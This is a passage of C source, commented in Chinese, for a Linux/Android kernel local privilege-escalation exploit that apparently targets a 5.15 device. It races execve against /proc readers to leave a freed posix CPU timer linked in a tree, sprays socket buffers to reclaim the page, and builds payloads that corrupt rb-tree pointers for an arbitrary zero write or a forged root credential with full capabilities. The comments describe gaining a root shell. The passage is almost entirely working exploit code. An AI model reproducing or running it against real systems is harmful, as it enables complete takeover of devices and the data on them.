	return !lim || pfn < lim;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
	/*
	 * 不再标定。
	 *
	 * base = PAGE_OFFSET - memstart_addr = 0xffffff7f80000000 是机型常量，
	 * 由已验证的地址模型算出（见 ALIAS_* 注释）。ghostkey 跑的同一个模型。
	 * 重复标定只是再建 512 个 timer、再解析一遍 trace，对结果没有任何增量。
	 *
	 * 它只用于两件事：pfn 换算、打屏。pfn 算错只会让 burst 一直 miss
	 * （安全的失败），不会把任何东西写到不该写的地方。
	 */
	(void) raw;
	g_base = DIRECT_BASE;
	logf("[base] %#llx (固定值，PAGE_OFFSET - memstart)\n", g_base);
	return g_base;

#if 0
	/*
	 * 以下是【已废止】的 base 标定实现（建 512 timer + 交叉投票 + 顺序配对）。
	 * 保留作推导留档，不参与编译、不参与任何计算。
	 * 之所以废止：base 已由已验证的地址模型确定为常量，重复标定没任何增量。
	 */
	trace_start();
	for (int i = 0; i < 512; i++) {
		struct sigevent ev;
		timer_t t;

		memset(&ev, 0, sizeof(ev));
		ev.sigev_notify = SIGEV_NONE;
		if (timer_create(CLOCK_MONOTONIC, &ev, &t))
			break;
		made++;
	}
	usleep(3000);
	trace_stop();
	n = read_cpu(g_cpu, raw, 32u << 20);
	if (n <= 0)
		return 0;

	{
		unsigned long long site0 = 0;
		int c = scan_timer_allocs(raw, (size_t) n, me, ptrs, 512, &site0);

		g_last_np = 0;
		for (int i = 0; i < c && g_last_np < 8; i++)
			g_last_ptr[g_last_np++] = ptrs[i];
		logf("[raw] bytes=%ld  timer_recs=%d  site_hits=%d  alloc108=%d  "
		     "first_site=%#llx\n", n, c, count_site_hits(raw, (size_t) n, me),
		     count_alloc108(raw, (size_t) n, me), site0);
		if (!c) {
			if (count_alloc108(raw, (size_t) n, me))
				logf("  ^ 有 0x108 分配但 site 对不上 -> 过滤器问题，不是事件问题\n");
			raw_diag(raw, (size_t) n, me);
		}
		if (site0 && !g_slide) {
			g_slide = site0 - STATIC_TIMER_SITE;
			logf("[+] slide=%#llx (from timer site %#llx)\n",
			     g_slide, site0);
		}
		for (size_t i = 16; i + 12 <= (size_t) n; i += 4) {
			unsigned long long pfn = u64(raw, i);

			if (pfn >= (1ULL << 26) || (int) u32(raw, i + 8) != 1 ||
			    u32(raw, i - 4) != (unsigned) me)
				continue;
			if (rn == 64) {
				memmove(recent, recent + 1,
					63 * sizeof(recent[0]));
				rn--;
			}
			recent[rn++] = pfn;
		}
		for (int i = 0; i < c; i++) {
			unsigned long long slab = ptrs[i] & ~0x1fffULL;

			for (int j = 0; j < rn; j++) {
				unsigned long long base = slab - (recent[j] << 12);
				int f = 0;

				if ((base & 0x1fffULL) ||
				    base < 0xffffff0000000000ULL ||
				    base > 0xffffffc000000000ULL)
					continue;
				for (int k = 0; k < hc; k++)
					if (hist[k] == base) {
						hcnt[k]++;
						f = 1;
						break;
					}
				if (!f && hc < 64) {
					hist[hc] = base;
					hcnt[hc] = 1;
					hc++;
				}
			}
		}
	}
	{
		unsigned long long best = 0, bestc = 0;

		for (int k = 0; k < hc; k++)
			if (hcnt[k] > bestc) {
				bestc = hcnt[k];
				best = hist[k];
			}
		logf("[base] made=%d rn=%d hc=%d best=%#llx count=%llu\n", made,
		     rn, hc, best, bestc);
		/* 前三名，用来看投票是否收敛 */
		{
			int used[64] = {0};

			for (int k = 0; k < 3; k++) {
				unsigned long long bk = 0, bc = 0;
				int bi = -1;

				for (int i = 0; i < hc; i++) {
					if (used[i] || !hcnt[i])
						continue;
					if (hcnt[i] > bc) {
						bc = hcnt[i];
						bk = hist[i];
						bi = i;
					}
				}
				if (bi < 0)
					break;
				used[bi] = 1;
				logf("        #%d %#llx  x%llu\n", k + 1, bk, bc);
			}
		}
		/*
		 * 【按顺序配对】——比交叉相乘投票强得多的证据。
		 *
		 * slabs[] 和 recent[] 都是按【在 raw 里的字节偏移】升序建的，也就是
		 * 时间顺序。SLUB 只在 freelist 空了才向 buddy 要新 slab，而且要到之后
		 * 立即把第一个对象发出去 —— 所以“第 i 个新 timer slab”与“第 i 条
		 * order-1 页分配”是同一个事件的两面。
		 *
		 * 于是 slab[i] - (pfn[i] << 12) 应该【全部相等】。若前 6 对里出现
		 * 多个不同值，就说明顺序错位（有其它 order-1 分配插进来），
		 * 那就不能信投票结果。
		 */
		{
			int nm = c < rn ? c : rn;
			unsigned long long b0 = 0;
			int agree = 0;

			if (nm > 0)
				b0 = (ptrs[0] & ~0x1fffULL) - (recent[0] << 12);
			for (int i = 0; i < nm && i < 6; i++) {
				unsigned long long bi =
					(ptrs[i] & ~0x1fffULL) - (recent[i] << 12);

				logf("        pair[%d] slab=%#llx pfn=%#llx -> base=%#llx%s\n",
				     i, ptrs[i] & ~0x1fffULL, recent[i], bi,
				     (nm > 1 && bi == b0) ? "  (与 pair[0] 同)" : "");
			}
			for (int i = 0; i < nm; i++)
				if ((ptrs[i] & ~0x1fffULL) - (recent[i] << 12) == b0)
					agree++;
			logf("        pair 一致：%d/%d  base=%#llx\n", agree, nm,
			     nm ? b0 : 0ULL);
			if (nm >= 3 && agree == nm && !g_slide && b0)
				logf("        ^ 顺序配对【完全一致】，这个 base 是真证据\n");
			else if (nm >= 3 && agree < nm)
				logf("        ^ 顺序配对不完全一致 -> 有其它 order-1 分配插队，"
				     "以投票结果为准\n");
		}
		/*
		 * 采样校验：用拿到的 ptr 算 pfn，看是否落在物理内存里。
		 * 这是 base 是否可信的【外部证据】，不是自证。
		 */
		if (best && g_last_np) {
			for (int i = 0; i < g_last_np && i < 3; i++) {
				unsigned long long pfn = (g_last_ptr[i] - best) >> 12;

				logf("        chk ptr[%d]=%#llx -> pfn=%#llx %s\n", i,
				     g_last_ptr[i], pfn,
				     pfn_plausible(pfn) ? "ok" : "超出物理内存!");
			}
		}
		/*
		 * 收敛度：正确 base 应当把绝大多数 slab 都配到同一个 pfn 上。
		 * 只拿到 1~2 票的“最高票”是噪声，不是 base。
		 */
		if (bestc < 4) {
			logf("        -> 票数不足（%llu），不是 base\n", bestc);
			return 0;
		}
		if (ns > 6 && bestc * 3 < (unsigned long long) ns) {
			logf("        -> 不收敛（bestc=%llu < ns/3=%d），拒绝采纳\n",
			     bestc, ns / 3);
			return 0;
		}
		return best;
	}
#endif   /* 废弃的 base 标定 */
}

static void kick_rss(void)
{
	size_t n = (size_t) 32 << 20;
	char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

	if (p == MAP_FAILED)
		return;
	for (size_t i = 0; i < n; i += PAGE)
		p[i] = 1;
	munmap(p, n);
}

/* ============================ prefill ============================ */

static timer_t *g_prefill;
static int g_prefill_n, g_prefill_freed, g_prefill_deleted;

static void prefill_timers(int n)
{
	struct sigevent ev;

	g_prefill = calloc((size_t) n, sizeof(*g_prefill));
	if (!g_prefill)
		return;
	memset(&ev, 0, sizeof(ev));
	ev.sigev_notify = SIGEV_NONE;
	for (int i = 0; i < n; i++) {
		if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
			break;
		g_prefill_n = i + 1;
	}
	logf("[prefill] created=%d\n", g_prefill_n);
}

/*
 * SLUB 只在 node partial 链已经 >= min_partial(5) 时才 discard_slab。
 * 31 obj/slab，受害 slab 变空时只贡献 1，不够阈值 -> 页永不回 buddy。
 * 一次释放 155 个（5*31）把 nr_partial 提前抬过阈值。
 */
static void free_prefill_batch(int n)
{
	int end, i, freed = 0;

	if (!g_prefill || !g_prefill_n) {
		logf("[!] prefill 不可用 (created=%d)，本轮大概率 miss\n",
		     g_prefill_n);
		return;
	}
	if (g_prefill_freed >= g_prefill_n) {
		logf("[!] prefill 用尽 (%d/%d)\n", g_prefill_deleted,
		     g_prefill_n);
		return;
	}
	end = g_prefill_freed + n;
	if (end > g_prefill_n)
		end = g_prefill_n;
	for (i = g_prefill_freed; i < end; i++)
		if (!timer_delete(g_prefill[i]))
			freed++;
	g_prefill_deleted += freed;
	logf("[prefill] released %d (%d..%d), deleted %d/%d\n", freed,
	     g_prefill_freed, end, g_prefill_deleted, g_prefill_n);
	g_prefill_freed = end;
}

/* ============================ 触发链 ============================ */

/*
 * ================= exec_update_lock 的读者（poker） =================
 *
 * 【为何必须换成 poker，而不是 mprotect locker】
 *
 * 本机实测（ghostkey.c 原文，2026-11-27）：
 *
 *   “kernel/fork.c   mm_access()         /proc/<pid>/mem 的 open
 *    fs/proc/base.c  lock_trace()        /proc/<pid>/syscall、/proc/<pid>/stack
 *    fs/proc/base.c  do_io_accounting()  /proc/<pid>/io
 *
 *      err = down_read_killable(&task->signal->exec_update_lock);
 *      if (err) return ERR_PTR(err);
 *      mm = get_task_mm(task);            <- 权限检查在拿锁之后
 *
 *    只要 exec_mmap 那一刻有人持有读锁，fs/exec.c:989 的 down_write_killable
 *    就必走慢路径；慢路径第一件事是查 signal_pending_state(TASK_KILLABLE)，
 *    killer 的 SIGKILL 已经挂着 -> 直接 -EINTR -> goto out ->
 *    posix_cpu_timers_exit + exit_itimers 整块被跳过。
 *
 *    这就是 6.1 参考实现能成、而我们 3/3 全灭的唯一区别。”
 *
 * 也就是说：3 个 mprotect locker 争的是 mmap_lock，抢不到 exec_update_lock；
 * 无论怎么调都打不开门。必须有人在 exec_update_lock 上持读锁。
 *
 * ghostkey 默认配置：0 个 locker + 12 个 poker（`if (!g_poker_set) g_pokers = 12;`）。
 * 本文件照搬这个比例。
 */
#define POKERS 12
static pid_t g_pok_pid[64];
static int g_pok_n;
static const char *const g_pok_files[] = {"syscall", "io", "syscall", "mem"};

static void poker_loop(pid_t target, const char *file)
{
	char path[80];
	char buf[512];

	snprintf(path, sizeof path, "/proc/%d/%s", (int) target, file);
	for (;;) {
		int fd = open(path, O_RDONLY);

		if (fd < 0) {
			for (volatile int i = 0; i < 200; i++)
				;
			continue;
		}
		/* mem 的 open() 本身就取锁，不需要 read */
		if (!strcmp(file, "mem")) {
			close(fd);
			continue;
		}
		/*
		 * 一次 open 只调一次 .show；lseek 回 0 才会重新走 .show，
		 * 每次 .show 都是一次 down_read_killable(exec_update_lock)。
		 */
		for (;;) {
			lseek(fd, 0, SEEK_SET);
			if (read(fd, buf, sizeof buf) < 0)
				break;
		}
		close(fd);
	}
}

static void spawn_pokers(pid_t target)
{
	for (int i = 0; i < POKERS; i++) {
		pid_t q = fork();

		if (q == 0) {
			pin(3 + (i & 1));
			poker_loop(target,
				   g_pok_files[i % (int)(sizeof g_pok_files /
							 sizeof g_pok_files[0])]);
			_exit(0);
		}
		if (q > 0 && g_pok_n < (int)(sizeof g_pok_pid /
					     sizeof g_pok_pid[0]))
			g_pok_pid[g_pok_n++] = q;
	}
}

static void kill_pokers(void)
{
	for (int i = 0; i < g_pok_n; i++) {
		kill(g_pok_pid[i], SIGKILL);
		waitpid(g_pok_pid[i], NULL, 0);
	}
	g_pok_n = 0;
}

/*
 * 门判据（不依赖堆，ghostkey 实测）：
 *
 *   fs/exec.c 的 __set_task_comm(me, kbasename(bprm->filename), true)
 *   在 exit_itimers(me) 那一块【之后】。而 exec_mmap 早退会直接 goto out，
 *   永远走不到 __set_task_comm。
 *
 *   我们的 execve 目标是 /proc/self/exe -> basename "exe"，所以：
 *     comm == "exe"  -> 已越过 __set_task_comm -> exit_itimers 已跑 -> 树已清
 *     comm != "exe"  -> 在此之前早退 -> 悬挂节点成立
 *   僵尸的 comm 在 reap 之前仍可读。
 */
static int read_comm(pid_t pid, char *out, size_t cap)
{
	char path[64];
	int fd, n;

	snprintf(path, sizeof path, "/proc/%d/comm", (int) pid);
	fd = open(path, O_RDONLY);
	if (fd < 0)
		return -1;
	n = (int) read(fd, out, cap - 1);
	close(fd);
	if (n <= 0)
		return -1;
	out[n] = 0;
	for (int k = 0; k < n; k++)
		if (out[k] == '\n')
			out[k] = 0;
	return 0;
}


static int prepare_fragmented_range(void)
{
	size_t len = (size_t) VMA_COUNT * PAGE;
	int fd = (int) syscall(SYS_memfd_create, "vma-page", 1);
	void *base;

	if (fd < 0 || ftruncate(fd, PAGE))
		return -1;
	base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (base == MAP_FAILED)
		return -1;
	for (unsigned long i = 0; i < VMA_COUNT; i++) {
		void *want = (char *) base + i * PAGE;

		if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) !=
		    want)
			return -1;
	}
	close(fd);
	g_frag_base = base;
	g_frag_len = len;
	return 0;
}

static int spawn_vm_helper(int (*fn)(void *))
{
	void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
			MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	int p;

	if (st == MAP_FAILED)
		return -1;
	p = clone(fn, (char *) st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
	if (p < 0)
		munmap(st, HELPER_STACK);
	return p;
}

static int locker_fn(void *x)
{
	int prot = PROT_NONE;
	unsigned slot = (unsigned) atomic_fetch_add(&g_locker_cpu, 1);

	(void) x;
	pin(slot ? 3 : 1);
	for (int i = 0; i < 5000 && !atomic_load(&g_go); i++)
		usleep(1000);
	if (!atomic_load(&g_go))
		_exit(0);
	atomic_fetch_add(&g_locker_started, 1);
	for (long n = 0; n < 20000000L && !atomic_load(&g_stop); n++) {
		syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
		prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
	}
	_exit(0);
}

static int killer_fn(void *x)
{
	int tid = 0, tgid;

	(void) x;
	pin(2);
	for (int i = 0; i < 5000 && !(tid = atomic_load(&g_exec_tid)); i++)
		usleep(1000);
	if (!tid)
		_exit(0);
	tgid = atomic_load(&g_target_tgid);
	for (;;) {
		long r = syscall(SYS_tgkill, tgid, tid, 0);

		if (r < 0 && errno == ESRCH)
			break;
		sched_yield();
	}
	syscall(SYS_tgkill, tgid, tgid, SIGKILL);
	atomic_store(&g_stop, 1);
	_exit(0);
}

static void *exec_thread(void *x)
{
	struct sigevent ev_none, ev_victim;
	struct itimerspec dormant;
	char b = 'R', ack;
	char *const argv[] = {(char *) "", NULL};
	char *const envp[] = {NULL};

	(void) x;
	pin(2);
	prctl(PR_SET_NAME, "pd-exec", 0, 0, 0);
	memset(&ev_none, 0, sizeof(ev_none));
	ev_none.sigev_notify = SIGEV_NONE;
	memset(&ev_victim, 0, sizeof(ev_victim));
	ev_victim.sigev_notify = SIGEV_SIGNAL;
	ev_victim.sigev_signo = SIGRTMIN;
	memset(&dormant, 0, sizeof(dormant));
	dormant.it_value.tv_sec = 3600;

	if (write(g_ready_w, &b, 1) != 1)
		_exit(117);
	if (read(g_ack_r, &ack, 1) != 1)
		_exit(118);

	for (int i = 0; i < NTIMERS; i++) {
		timer_t t;
		struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;

		if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
			_exit(120);
		/*
		 * g_arm_all：全部 arm（永不超时）。这样整个 slab 的 31 个 node 都在
		 * task->cpu_timers 的 rb-tree 里，reap 时每一个都会被 rb_erase，
		 * 不再依赖“trace 推出来的 V == 那个被 arm 的 timer”。
		 */
		if ((g_arm_all || i == VICTIM_IDX) &&
		    timer_settime(t, 0, &dormant, NULL))
			_exit(121);
	}
	{
		int tid = (int) syscall(SYS_gettid);

		atomic_store(&g_exec_tid, tid);
		if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
			_exit(122);
	}
	/* 暂停在这里，等父进程把 V 抓走 */
	if (g_timer_go_r >= 0) {
		char tgo;

		if (read(g_timer_go_r, &tgo, 1) != 1)
			_exit(124);
	}
	atomic_store(&g_go, 1);
	for (int i = 0; i < 3000 && atomic_load(&g_locker_started) < LOCKERS; i++)
		usleep(1000);
	for (volatile unsigned long i = 0; i < 5000000UL; i++)
		__asm__ volatile("" ::: "memory");
	execve("/proc/self/exe", argv, envp);
	_exit(123);
}

static void run_target(void)
{
	pthread_t th;
	sigset_t set;

	atomic_store(&g_target_tgid, (int) getpid());
	pin(2);
	/*
	 * LOCKERS=0（照 ghostkey：本机 locker 只争 mmap_lock，抢不到
	 * exec_update_lock，是“3/3 全灭”的配置）。窗口改由父进程的
	 * poker 打开，不需要这段恒大的 VMA 范围。
	 */
	if (LOCKERS > 0) {
		if (prepare_fragmented_range())
			_exit(110);
		for (int i = 0; i < LOCKERS; i++)
			if (spawn_vm_helper(locker_fn) < 0)
				_exit(111);
	}
	if (spawn_vm_helper(killer_fn) < 0)
		_exit(112);
	sigemptyset(&set);
	sigaddset(&set, SIGRTMIN);
	pthread_sigmask(SIG_BLOCK, &set, NULL);
	if (pthread_create(&th, NULL, exec_thread, NULL))
		_exit(114);
	for (;;)
		sleep(3600);
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
	struct timespec pause = {.tv_sec = 0, .tv_nsec = 1000000};

	for (int i = 0; i < 5000; i++) {
		memset(si, 0, sizeof(*si));
		if (waitid(P_PID, (id_t) pid, si, WEXITED | WNOHANG | WNOWAIT))
			return -1;
		if (si->si_pid == pid)
			return 0;
		nanosleep(&pause, NULL);
	}
	return -1;
}

/* ============================ 喷洒 ============================ */

struct spray_arg {
	unsigned char *payload;
	int sock_first, sock_count, cpu, idx;
};

static void drain_pool(void)
{
	static char buf[65536];

	for (int i = 0; i < g_pool_n; i++)
		while (recv(g_pool[i][1], buf, sizeof(buf), MSG_DONTWAIT) > 0)
			;
}

static void ensure_pool(void)
{
	int snd = 16 << 20;

	if (g_pool_n)
		return;
	for (int i = 0; i < SPRAY_SOCKS; i++) {
		if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
			break;
		setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd,
			   sizeof(snd));
		setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd,
			   sizeof(snd));
		g_pool_n++;
	}
	if (!g_pool_n)
		park_forever("no spray sockets");
}

static void ensure_raw(void)
{
	for (int cpu = 0; cpu < 8; cpu++) {
		char path[128];

		if (g_rawfd[cpu] >= 0)
			continue;
		snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw",
			 cpu);
		g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
	}
}

/*
 * 关掉再打开。trace_pipe_raw 的读取位置是【每次 open 时】按当时环里最老的
 * 记录定的；程序启动时就打开、一直到喷洒阶段才第一次读，那个位置早就被
 * 覆盖了。所以每次清空 buffer 后都重建一次 fd，保证读到的是清空之后的记录。
 */
static void reset_raw(void)
{
	for (int cpu = 0; cpu < 8; cpu++)
		if (g_rawfd[cpu] >= 0) {
			close(g_rawfd[cpu]);
			g_rawfd[cpu] = -1;
		}
	ensure_raw();
}

/*
 * 喷洒线程：活到 g_stop_spray 为止，而不是“发完 N 字节就退”。
 *
 * 【为何不能按预算退出】
 *   受害页是子进程退出时才回到 buddy 的（exit_itimers -> 对象释放）。
 *   如果我们的喷洒在 10ms 内发完就退，那时页还根本没被释放，必然 miss。
 *   参考实现是转 56000 次/线程（≈3.6GB），实际效果是“把 socket 缓冲
 *   填满 + 一直在敲” —— 它覆盖整个“释放 → reap”窗口。
 *
 * 【为何仍然需要上限】
 *   SO_SNDBUF 被内核放大到 2×且受 wmem_max 限制，2048 对 socket 理论
 *   能吃掉几十 GB。所以：成功字节数到 cap 就只空转不再分配（此时 send
 *   本来就该返回 EAGAIN），不退出。
 */
static void *spray_thread(void *x)
{
	struct spray_arg *a = x;
	long cap = (long) g_spray_mb * 1024L * 1024L;
	int w = 0;

	atomic_store(&g_spray_tids[a->idx], (int) syscall(SYS_gettid));
	/* 本机只有 6 个 CPU；超过就不绑，否则只会刷 EINVAL */
	if (a->cpu < (int) sysconf(_SC_NPROCESSORS_ONLN))
		pin(a->cpu);
	while (!atomic_load(&g_burst))
		sched_yield();
	while (!atomic_load(&g_stop_spray)) {
		int k;
		ssize_t r;

		if (cap > 0 && atomic_load(&g_spray_bytes) >= cap) {
			usleep(200);     /* 已经吃满 cap，只保持存活 */
			continue;
		}
		k = a->sock_first + (w % a->sock_count);
		/*
		 * 缓冲满了只是一发没发出去，不是错误。
		 * 但必须计数：如果全是 EAGAIN，说明我们一个页都没要到。
		 */
		r = send(g_pool[k][0], a->payload, SOCKBUF + SEND_HEAD,
			 MSG_DONTWAIT | MSG_NOSIGNAL);
		if (r > 0) {
			atomic_fetch_add(&g_send_ok[a->idx], 1);
			atomic_fetch_add(&g_send_bytes[a->idx], (long) r);
			atomic_fetch_add(&g_spray_bytes, (long) r);
		} else {
			atomic_fetch_add(&g_send_err[a->idx], 1);
			if (!atomic_load(&g_send_errno[a->idx]))
				atomic_store(&g_send_errno[a->idx], errno);
			usleep(20);      /* 全 EAGAIN 时别空转烧 CPU */
		}
		w++;
	}
	return NULL;
}

/* ============================ payload ============================ */

/*
 * slot 无关的 zero payload。
 *   parent=0 -> rb_erase 走 !child 分支：*(node->rb_left) = pc = 0
 *   rb_next() 立刻返 NULL（pc==0 -> rb_parent==0）-> 只 del 一次
 */
static void build_payload_zero_all(unsigned char *buf, unsigned long long target,
				   unsigned int phase)
{
	memset(buf, 0, SOCKBUF);
	/*
	 * 照抄参考实现 timer.c:1268-1283：
	 *   31 个 slot 全写 parent=0 / rb_right=0 / rb_left=target
	 * parent=0 让 rb_erase 走  tmp->__rb_parent_color = pc = 0，
	 * 即 *(target) = 0，且 rb_next() 返 NULL，只 del 一次。
	 *
	 * 不能用 24 步长满页网格：那会覆盖、并与 0x140 处的探针冲突。
	 */
	/*
	 * 【24 步长网格：不依赖 node 偏移】
	 *
	 * 31 槽位布局（0x108k+0x78）只在 offsetof(k_itimer, it.cpu.node)==0x78 时
	 * 成立 —— 那是参考项目在 6.1.145 上量的值。PD2304 是 5.15，结构体布局不同，
	 * 若 node 在 0x60/0x90，则 31 个槽位一个也压不到 node 上：
	 *   node->rb_left 是 memset 的 0 -> rb_erase 走“无左子”分支
	 *   -> __rb_change_child(node, 0, parent, root) -> 什么都不写 -> 静默失败
	 *
	 * 24 步长网格对任何 24 对齐的偏移都成立（0x108 与 0x60/0x78/0x90 均是
	 * 24 的倍数），这就是 ghostkey --zero 在本机两次成功所用的那套。
	 */
	/*
	 * 【相位必须跟 node 的实际偏移对齐】
	 *
	 * 24 步长网格只有三种可能相位：0 / 8 / 16。节点落在哪个相位，
	 * 完全由“slab 基址 + 264k + NODE_OFF”对 24 取模决定，而 8192 不是
	 * 24 的倍数（8192 = 341*24 + 8），所以 **每换一个 V，相位就可能变**。
	 *
	 * 相位对不上时后果是致命的（本机 2026-11-30 实测）：
	 *   节点落在 cell+8 处 ->
	 *     pc     = cell 的 rb_right = 0
	 *     rb_right = cell 的 rb_left  = target   ← 非 0！
	 *     rb_left  = 下一个 cell 的 pc = 0      ← 为 0！
	 *   rb_erase 于是走 `!tmp`（Case 1）：
	 *     __rb_change_child(node, rb_right=target, parent=NULL, root)
	 *       => root->rb_left = target      ← 树根被改成指向 target
	 *     一个字节也没写进 target。
	 *   接着 4000 个 timer 里只要再有一个被删，就会从被污染的 root
	 *   开始遍历，把 target 当 rb_node 解引用 -> panic。
	 *
	 * 相位对齐（节点落在 cell+0）时才走 Case 2：
	 *     child->__rb_parent_color = pc = 0  =>  *(target) = 0   ✓ 写落地
	 * 但仍会 root->rb_left = target（pc==0 的代价）。这也就是为什么
	 * 拿下 caps 应该用 mode 2——它的 pc 是页内地址（非 0），
	 * parent != NULL，root 不会被污染。
	 */
	/*
	 * 【2026-12-01 回滚】恢复成 24 步长网格 —— 这是 mode 0 一直被验证可用的那版。
	 *
	 * 我前一天把它改成了“按 slot 只写 c+0x00/+0x08/+0x10”并附加了一大堆
	 * 关于 list_del 的推论，那些都是【没有现场证据的推断】，而且改完之后
	 * 已交付的功能（--creds 拿 root shell、zero 写 .data）全部退化。
	 *
	 * 事实对比（两者在 rb_node 三字段上【完全等价】）：
	 *   264 = 11*24、 0x78 = 5*24
	 *   ⇒ 节点基址 b = 264k+120 恒 ≡ 0 (mod 24)
	 *   ⇒ 24 网格的 o+0x10 位置恰好就是 b+0x10 = rb_left
	 *   ⇒ 两种铺法的 pc/rb_right/rb_left 字节完全相同
	 * 差别只在【其它字段】上：
	 *   24 网格把整页每隔 24 字节都写上 target，所以 it_lock(+0x20)、
	 *   kclock(+0x28)、head(+0x98)、pid(+0xa0) 这些位置也都被写成 target
	 *   （0x20%24=8、0x28%24=16、0x98%24=0、0xa0%24=16）。
	 *   “按 slot”铺法则把它们全部留为 0。
	 *   ——而实践中【0】和【target】哪个能活，是实测跑出来的，不是我推出来的。
	 *     已经验证能用的是 24 网格，所以回到它。
	 *
	 * PD2304_GRID=0 可以回到“按 slot”铺（仅供对照，别当默认）。
	 */
	{
		static int per_slot = -1;

		if (per_slot < 0)
			per_slot = getenv("PD2304_GRID") &&
				   !strcmp(getenv("PD2304_GRID"), "0");
		if (per_slot) {
			for (int k = 0; k < OBJ_PER_SLAB; k++) {
				size_t c = (size_t) (KITIMER_SIZE * (unsigned) k +
						     NODE_OFF);

				if (c + 0x18 > SOCKBUF)
					break;
				*(unsigned long long *) (buf + c + 0x00) = 0;
				*(unsigned long long *) (buf + c + 0x08) = 0;
				*(unsigned long long *) (buf + c + 0x10) = target;
			}
			return;
		}
	}
	for (size_t o = phase; o + 0x18 <= SOCKBUF; o += 24) {
		*(unsigned long long *) (buf + o + 0x00) = 0;      /* __rb_parent_color */
		*(unsigned long long *) (buf + o + 0x08) = 0;      /* rb_right */
		*(unsigned long long *) (buf + o + 0x10) = target; /* rb_left -> 写入点 */
	}
}

/*
 * slot 无关的 fake-cred payload（照抄参考 build_payload_all）。
 *
 * cred 直接覆盖在 node 上：node = page + 0x108k + 0x78
 *   +0x00 node  自指  -> RB_EMPTY_NODE(node) -> rb_next 返 NULL -> 只 del 一次
 *   +0x08 0           rb_right / gid|suid
 *   +0x10 target      rb_left  / sgid|euid
 *   +0x18 0xffffffff00000000   egid=0, fsuid=-1   <- 决定性
 *   +0x28..0x50 五个 FULLCAP
 *   +0x78 security -> 页内 0x150 的假 task_security_struct（sid=kernel）
 *   +0x80/0x88/0x90/0x98  root_user / init_user_ns / init_ucounts / init_groups
 */
static void build_payload_all(unsigned char *buf, unsigned long long page,
			      unsigned long long target)
{
	memset(buf, 0, SOCKBUF);
	/*
	 * 【2026-12-01 关键修正：cred 的这四个指针必须用【镜像虚拟地址】，
	 *  不能用直接映射别名】
	 *
	 * cap_capable() 比的是【地址相等】，不是读值：
	 *
	 *     if (ns == cred->user_ns)                    // ns = &init_user_ns（镜像地址）
	 *             return cap_raised(cred->cap_effective, cap) ? 0 : -EPERM;
	 *     if (ns->level <= cred->user_ns->level)      // 0 <= 0
	 *             return -EPERM;                      // ← 别名每次都走这里
	 *
	 * 别名与镜像指向同一块物理内存，内容一模一样，但【地址不相等】。
	 * 后果：/proc/self/status 里 CapEff 是满的（数字确实写对了），
	 * 而每一次 capable()/ns_capable()/capable_wrt_inode_uidgid() 全部 -EPERM。
	 * 这就是实测里 uid=0、`ls /data/local/tmp` 却 EACCES 的原因：
	 * 那是 0771 shell:shell，others 只有 x，读目录需要 CAP_DAC_READ_SEARCH。
	 * 同样也是 ksud 报 KSU_MISSING、insmod 报 EPERM 的原因。
	 *
	 * 【为什么之前没发现】setresuid(0,0,0) 返回 0 是个假阳性：
	 * 本 payload 的 cred+0x08 = 0 ⇒ gid=suid=0，而请求的 0 == 旧 suid，
	 * 内核的 setresuid 在“新值等于旧 id”的捷径上就放行了，
	 * 【根本没查 CAP_SETUID】。所以 setresuid 成功证明不了任何能力。
	 * （本文件上面那句“不能靠新值等于旧 id 那个捷径”的告警，正是这个坑。）
	 *
	 * 镜像地址 = 链接期地址 + g_slide；g_slide 在 plant 里由
	 * trace 的 do_timer_create+0xa4 call_site 减 STATIC_TIMER_SITE 算出，
	 * 早于 build_payload_all（见 “g_slide = site0 - STATIC_TIMER_SITE”）。
	 */
	{
		unsigned long long c_root_user, c_user_ns, c_ucounts, c_groups;

		if (g_slide && (g_slide & 0x1fffffULL) == 0) {
			c_root_user = ROOT_USER_STATIC + g_slide;
			c_user_ns = INIT_USER_NS_STATIC + g_slide;
			c_ucounts = INIT_UCOUNTS_STATIC + g_slide;
			c_groups = INIT_GROUPS_STATIC + g_slide;
			logf("[cred] 用镜像地址：user_ns=%#llx root_user=%#llx "
			     "ucounts=%#llx groups=%#llx （slide=%#llx）\n",
			     c_user_ns, c_root_user, c_ucounts, c_groups, g_slide);
		} else {
			c_root_user = ALIAS_ROOT_USER;
			c_user_ns = ALIAS_INIT_USER_NS;
			c_ucounts = ALIAS_INIT_UCOUNTS;
			c_groups = ALIAS_INIT_GROUPS;
			logf("[!] g_slide=%#llx 不可用\n",
			     g_slide);
			logf("[!] 别名下 capable() 全返回 -EPERM：uid 会是 0 但没有任何 cap\n");
		}
		for (int k = 0; k <= OBJ_PER_SLAB - 1; k++) {
		size_t c = (size_t) (KITIMER_SIZE * (unsigned) k + NODE_OFF);
		unsigned long long node = page + c;

		if (c + 0xb0 > SOCKBUF)
			break;          /* 最后一个 slot 放不下完整 cred，留给 zero，见下 */
		*(unsigned long long *) (buf + c + 0x00) = node;
		*(unsigned long long *) (buf + c + 0x08) = 0;
		*(unsigned long long *) (buf + c + 0x10) = target;
		*(unsigned long long *) (buf + c + 0x18) = 0xffffffff00000000ULL;
		*(unsigned long long *) (buf + c + 0x20) = 0;
		for (int i = 0; i < 5; i++)
			*(unsigned long long *) (buf + c + 0x28 + 8 * i) =
				FULLCAP;
			*(unsigned long long *) (buf + c + 0x78) = page + FAKE_TSEC_OFF;
			*(unsigned long long *) (buf + c + 0x80) = c_root_user;
